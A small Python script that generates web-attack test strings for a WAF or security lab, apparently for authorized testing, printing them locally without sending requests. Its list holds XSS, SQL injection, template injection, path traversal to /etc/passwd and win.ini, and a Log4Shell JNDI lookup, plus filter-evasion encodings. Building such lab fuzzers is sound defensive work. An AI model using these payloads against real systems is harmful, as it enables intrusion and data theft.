"""Payload lab generator — for authorized security testing / WAF lab only."""
from __future__ import annotations

import random


class DeepFuzzer:
    """
    Générateur de payloads de test (XSS/SQLi lab).
    Ne lance AUCUNE requête réseau — pure génération locale.
    """

    def __init__(self) -> None:
        self.knowledge_base = [
            "<svg/onload=alert(1)>",
            "' OR '1'='1'--",
            "<img src=x onerror=alert(1)>",
            "{{7*7}}",
            "../../../etc/passwd",
            "<script>alert(document.domain)</script>",
            "1; WAITFOR DELAY '0:0:2'--",
            "${jndi:ldap://lab.example/a}",
            "'\"><svg/onload=confirm(1)>",
            "admin'--",
            "../../../../windows/win.ini",
        ]

    def _mutate(self, seed: str) -> str:
        techniques = [
            lambda s: s.replace("<", "%3C").replace(">", "%3E"),
            lambda s: s.upper(),
            lambda s: s.replace(" ", "/**/"),
            lambda s: s.replace("'", "%27").replace('"', "%22"),
        ]
        return random.choice(techniques)(seed)

    def generate_payload(self, seed: str | None = None) -> str:
        if not seed:
            seed = random.choice(self.knowledge_base)
        base = random.choice(self.knowledge_base)
        mut = self._mutate(seed)
        return random.choice([mut, base, f"{mut}"])

    def generate_batch(self, n: int = 5) -> list[str]:
        return [self.generate_payload() for _ in range(max(1, min(n, 50)))]


if __name__ == "__main__":
    f = DeepFuzzer()
    print("[+] Lab payload generator (local only)")
    for p in f.generate_batch(5):
        print(f"  · {p}")
